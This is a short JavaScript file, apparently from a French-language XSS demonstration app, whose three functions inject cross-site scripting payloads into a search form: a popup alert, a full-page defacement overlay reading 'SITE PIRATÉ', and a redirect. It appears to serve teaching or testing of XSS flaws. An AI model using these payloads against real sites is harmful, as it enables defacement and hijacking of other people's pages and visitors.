/* public/js/script.js */
function testPopup() {
    document.getElementById('searchInput').value = "<svg onload=alert('XSS_Executé_Avec_Succès')>";
    document.getElementById('searchForm').submit();
}

function testDefacement() {
    document.getElementById('searchInput').value = "<img src=x onerror=\"document.body.innerHTML='<div style=\\'position:fixed;top:0;left:0;width:100%;height:100%;background:black;color:red;display:flex;align-items:center;justify-content:center;font-size:3rem;z-index:9999\\'>🚨 SITE PIRATÉ 🚨</div>'\">";
    document.getElementById('searchForm').submit();
}

function testRedirect() {
    document.getElementById('searchInput').value = "<img src=x onerror=\"window.location.href='https://www.google.com'\">";
    document.getElementById('searchForm').submit();
}